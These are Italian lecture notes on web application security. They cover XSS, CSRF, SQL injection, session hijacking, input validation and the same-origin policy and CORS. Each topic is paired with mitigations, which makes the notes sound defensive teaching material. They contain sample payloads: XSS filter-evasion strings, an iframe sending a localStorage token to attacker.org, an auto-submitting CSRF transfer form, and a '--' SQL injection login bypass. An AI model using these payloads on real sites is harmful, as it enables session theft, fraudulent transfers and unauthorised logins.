# Lezione 34 - Sicurezza delle Applicazioni Web

## Sicurezza delle applicazioni web

> [!def] Web Application Security
> La **sicurezza delle applicazioni web** è l'insieme delle misure e delle pratiche implementate per proteggere le applicazioni web dalle minacce informatiche.

Le web app giocano un ruolo cruciale nel business e nella comunicazione moderna, e proteggerle è essenziale per prevenire accessi non autorizzati, data breach e altre attività malevole. L'obiettivo della sicurezza è garantire la **confidenzialità**, l'**integrità** e la **disponibilità** sia dell'applicazione sia dei dati che gestisce.

## Livelli di sicurezza

La sicurezza nelle web app va gestita a livelli diversi:

- **Sicurezza a livello di rete**: riguarda la comunicazione tra l'app web e Internet; si concentra su cifratura dei dati (HTTPS), firewall che filtrano richieste HTTP malevole, monitoraggio e logging.
- **Sicurezza a livello applicativo**: riguarda le misure implementate all'interno dell'app web; comprende autenticazione e autorizzazione, validazione degli input per l'integrità dei dati, gestione delle sessioni, riservatezza dei dati.

La sicurezza a livello di rete protegge i canali di comunicazione e l'infrastruttura, difendendo dagli attacchi rivolti al livello di rete come sniffing e MitM; esempi sono il filtraggio delle richieste HTTP invalide, il blocco degli attacchi DDoS con un firewall e la corretta cifratura del traffico.

La sicurezza a livello applicativo riguarda i meccanismi interni e le funzionalità dell'app web, e mitiga i rischi associati all'applicazione stessa: gli attacchi possono infatti nascondersi dentro richieste HTTP valide e sfruttare le vulnerabilità del modo in cui l'app è implementata.

Lo studio della sicurezza delle web app si concentra sul livello applicativo, assicurando che le applicazioni sviluppate non contengano vulnerabilità, e comprende i meccanismi di sicurezza implementati nei browser moderni, come CORS.

## Il panorama delle vulnerabilità

La situazione è piuttosto critica: un numero significativo di web app è affetto da almeno una vulnerabilità.

> [!def] OWASP
> L'**OWASP** (Open Worldwide Application Security Project) è un'organizzazione non-profit che raccoglie dati sulle vulnerabilità e pubblica rapporti periodici sulle classi di vulnerabilità più diffuse (OWASP Top 10).

Ci si concentra qui su un piccolo sottoinsieme di vulnerabilità frequenti nelle web app, in grado di causare danni gravi ma facili da mitigare o prevenire:

- **Cross-Site Scripting (XSS)**.
- **Cross-Site Request Forgery (XSRF o CSRF)**.
- **SQL Injection**.
- **Session attacks** (Session Hijacking).
- **Validazione degli input insufficiente**, che porta ad attacchi all'integrità dei dati.

## Cross-Site Scripting

> [!def] Cross-Site Scripting
> Un attacco **Cross-Site Scripting (XSS)** mira a iniettare codice client-side malevolo in siti web altrimenti fidati: l'attaccante sfrutta debolezze dell'app per inviare codice malevolo ad altri utenti.

Le debolezze che abilitano l'attacco si verificano quando l'app mostra input non fidato, per esempio proveniente dagli utenti, senza una validazione o un escaping (encoding) appropriati. L'utente può essere attaccato semplicemente cliccando un link malevolo che contiene il payload:

```html
<a href="https%3A%2F%2Flegit.app%3Fq%3D%3Cscript%3Ealert(%22XSS%22)%3C%2Fscript%3E">qui</a>
```

### Conseguenze

Il codice client-side iniettato viene eseguito dal browser come se fosse codice fidato, perché è indistinguibile dal JavaScript legittimo, e può fare tutto ciò che può fare un JavaScript fidato:

- accedere e manipolare i **cookie**, per esempio gli id di sessione;
- accedere a `localStorage` e `sessionStorage`, dove possono stare token o altri dati privati;
- manipolare la pagina web, ad esempio alterando link e form o aggiungendo contenuti;
- eseguire azioni, come generare eventi click o inviare form come l'utente.

### Filter evasion

Applicare filtri all'input, per esempio rimuovere `<script>` e `</script>` o ogni occorrenza di `<` e `>`, sembra ragionevole ma non basta: i payload XSS possono essere molto più astuti ed esistono tecniche dedicate di **filter evasion**. Ci sono altri modi per iniettare codice JavaScript in una pagina, come l'attributo `src` di un `iframe` con schema `javascript:`, anche spezzando la parola chiave con tab o entità HTML, oppure gestori di eventi come `onerror` di `<img>` con codice codificato come entità numeriche (l'OWASP pubblica una filter evasion cheatsheet).

```html
<iframe src="javascript:alert('XSS')">
<iframe src="jav&#x09;ascript:alert('XSS')">
```

### Esfiltrazione dei dati

Accedere al token API o al cookie di sessione non basta: l'attaccante deve anche portarli fuori dal browser della vittima, per esempio:

- reindirizzando la finestra o un `iframe` a un URL malevolo;
- aggiungendo un'immagine la cui source è l'URL malevolo (bloccata da alcuni browser moderni);
- caricando un foglio di stile il cui `href` è un URL malevolo.

```html
<iframe src="javascript:window.location.href =
  `https://attacker.org?token=${localStorage.getItem('token')}`">
</iframe>
```

### Sanitizzazione corretta

> [!warning] I filtri non sono la soluzione
> Non bisogna fare affidamento solo su approcci di filtraggio, a meno che non sia assolutamente necessario: il modo migliore di risolvere il problema è fare l'escaping (sanitizzazione) corretta degli input quando vengono inseriti nelle pagine web.

L'escaping converte i caratteri pericolosi come `<`, `>`, `"` in **entità HTML** innocue, così il payload appare come testo invece di essere eseguito; esistono soluzioni dedicate nella maggior parte dei framework e dei linguaggi, oltre a librerie dedicate come `sanitize` per Node.js.

```html
&lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt;
```

### Il modello di sicurezza di Angular

- Angular **sanitizza automaticamente** tutti i dati non fidati legati o interpolati in un template; per impostazione predefinita tutti i dati sono considerati non fidati.
- Si può marcare esplicitamente un dato come fidato con `DomSanitizer`, che include metodi come `bypassSecurityTrustHtml(value: string): SafeHtml`, i quali marcano i dati come fidati in contesti specifici aggirando il meccanismo di sicurezza predefinito.

> [!warning] Uso di DomSanitizer
> I metodi di `DomSanitizer` che aggirano la sanitizzazione devono essere usati con cautela.

La correzione corretta di una XSS consiste nel non aggirare la sanitizzazione: per esempio, assegnare alla proprietà il valore grezzo al posto del risultato di `bypassSecurityTrustHtml`.

```ts
// this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
this.searchValue = queryParam
```

## Cross-Site Request Forgery

> [!def] Cross-Site Request Forgery
> Un attacco **Cross-Site Request Forgery (CSRF o XSRF)** mira a costringere un utente finale a eseguire azioni non intenzionali su un'applicazione web su cui è attualmente autenticato.

Le azioni non intenzionali possono includere operazioni che modificano lo stato, come trasferire fondi o cambiare l'email associata a un account; se la vittima è un utente con privilegi di amministrazione, l'attacco può compromettere l'intera applicazione web.

### Dinamica dell'attacco

- L'utente clicca un link malevolo dal browser in cui è attualmente loggato all'app legittima.
- La pagina malevola invia un form all'app legittima, come se l'utente stesse per esempio eseguendo un bonifico verso l'attaccante.
- Il browser della vittima nota che la richiesta è diretta all'app legittima e rimanda il cookie di autenticazione.

![[019a01460e4f6ca85a94169707da33178c08561968eaa5a8d5f3c1b8632447cf.jpg|450]]

Il form può essere nascosto e inviato automaticamente da un script:

```html
<form style="display:none;" method="POST" action="https://bank.com/transfer">
  <input type="text" name="to" value="EvilZampurian">
  <input type="number" name="amount" value="999.99">
  <input type="submit" id="submit" value="submit">
</form>
<script>document.getElementById("submit").click();</script>
```

### Mitigazione con il synchronizer token pattern

> [!def] Synchronizer token pattern
> Il modo migliore di mitigare le vulnerabilità CSRF è l'approccio **token-based**, detto synchronizer token pattern: l'app genera un token CSRF specifico della sessione, lo inserisce nei form sensibili e ne verifica la corrispondenza all'invio.

Il funzionamento:

- l'app web genera un **token CSRF** specifico della sessione e lo salva nella sessione;
- il token è incluso, in un campo nascosto, nei form sensibili;
- all'invio, il token è ritrasmesso all'app web, che verifica che sia lo stesso che ha generato e salvato nella sessione corrente.

L'attaccante non può indovinare il token CSRF, a condizione che non esistano vulnerabilità XSS e che i token CSRF non siano prevedibili.

```html
<input type="hidden" name="csrf" value="x5e1e">
```

### Contromisure nei framework

- La maggior parte dei framework include capacità di protezione CSRF: esistono molti middleware per Express, come `tiny-csrf`, Angular include contromisure CSRF, e Spring protegge i metodi POST per impostazione predefinita con un meccanismo a token.
- Se le capacità di protezione sono disponibili, bisogna leggere la documentazione e usarle correttamente; se non lo sono, bisogna comunque implementare una protezione CSRF propria per le operazioni sensibili.

## SQL Injection

> [!def] SQL Injection
> Le **SQL Injection** consistono nell'iniettare codice malevolo, proveniente da input utente non sanitizzati, nelle query verso il database; contrariamente al nome, anche le query verso database NoSQL possono essere vulnerabili allo stesso modo.

Le conseguenze possibili sono la fuga di dati privati, la modifica dei dati del database (create, update, delete), violazioni del controllo degli accessi e, in alcuni casi, persino l'esecuzione di codice arbitrario sul server del database.

### La vulnerabilità

Nel codice di autenticazione mostrato nella fonte, i parametri della richiesta `email` e `password` sono inseriti direttamente nella query SQL eseguita sul database:

```ts
models.sequelize.query(`
  SELECT * FROM Users
  WHERE email = '${req.body.email || ''}'
  AND password = '${security.hash(req.body.password || '')}'
  AND deletedAt IS NULL`, { model: UserModel, plain: true })
```

Con un login normale i valori si sostituiscono nella query senza alterarne struttura e natura, e la funzionalità di login funziona come previsto.

### Sfruttamento

Non si può fidare degli input utente: un attaccante che inserisce `luigi@webtech-sh.op'--` come email riesce a entrare come quell'utente, perché la sequenza `--` inizia un commento su singola riga in SQL e così il controllo della password viene commentato via:

```sql
SELECT * FROM Users
WHERE email = 'luigi@webtech-sh.op' -- AND password = 'dontknowthislol' AND deletedAt IS NULL
```

### Prevenzione

La prevenzione si basa su **prepared statements** con query parametrizzate o **stored procedures**:

```ts
models.sequelize.query(
  `SELECT * FROM Users
   WHERE email = $1 AND password = $2 AND deletedAt IS NULL`,
  { bind: [req.body.email, security.hash(req.body.password)],
    model: models.User, plain: true })
```

## Session Hijacking

> [!def] Session Hijacking
> Il **session hijacking** indica attacchi mirati a compromettere il token di sessione, tipicamente rubando un token valido o predicendo uno.

## Validazione degli input

> [!warning] La validazione client-side non basta
> La validazione lato client è un'ottima pratica per l'usabilità, ma può essere completamente aggirata dagli attaccanti: la validazione va sempre eseguita anche lato server.

Una corretta validazione degli input è una parte fondamentale per garantire l'integrità dei dati in un'applicazione web. La validazione client-side presenta gli errori all'utente il prima possibile, ma gli attaccanti possono accedere e manipolare il codice client-side o generare richieste HTTP direttamente: per esempio, un'interfaccia che permette solo valutazioni da 1 a 5 può essere aggirata inviando direttamente la richiesta POST con `"rating": 0`.

## Il modello di sicurezza dei browser

I browser moderni impongono un modello di sicurezza rigoroso per migliorare la sicurezza e bloccare certe classi di attacchi; come sviluppatori web bisogna conoscere i meccanismi di sicurezza in atto e come lavorarci, come la Same-origin Policy.

### Same-origin Policy

> [!def] Same-origin Policy
> Per impostazione predefinita, un documento o uno script può interagire solo con risorse della **stessa origine**: stessa origine significa che l'URL ha lo stesso protocollo, la stessa porta e lo stesso host.

Confronto con il documento `http://store.webtech.com/cat/index.html`:

| URL | Stessa origine | Motivo |
|---|---|---|
| http://store.webtech.com/pages/about.html | Sì | Differisce solo il percorso |
| http://store.webtech.com/img/logo.png | Sì | Differisce solo il percorso |
| https://store.webtech.com/page.html | No | Protocollo diverso |
| http://store.webtech.com:81/dir/page.html | No | Porta diversa (http è la porta 80 predefinita) |
| http://course.webtech.com/cat/index.html | No | Host diverso |

Anche se esistono piccole differenze tra browser, la same-origin policy si applica in generale ai dati scaricati da codice JavaScript con `fetch()` o `XMLHttpRequest`.

### CORS

Il **Cross-Origin Resource Sharing (CORS)** è il meccanismo che permette a un server di aggirare la Same-origin Policy e dichiarare che i suoi contenuti possono essere accessibili anche da alcune origini diverse dalla propria. CORS è basato su header:

- il browser allega un header `Origin` alle richieste `fetch` in uscita;
- il server può includere nella risposta un header `Access-Control-Allow-Origin`, il cui valore specifica quali origini possono usare i dati: per esempio `*` permette ogni origine, altrimenti si indica una origine precisa;
- se nessun header è specificato, per impostazione predefinita le richieste cross-origin sono vietate;
- il browser verifica che `Access-Control-Allow-Origin` corrisponda a `Origin`: in caso positivo il codice client può accedere ai dati, altrimenti la richiesta è bloccata.

![[dd635bcece67c5343bc8def6d4be37ef15a469d63d21067445a981c99f2f7b4c.jpg|350]]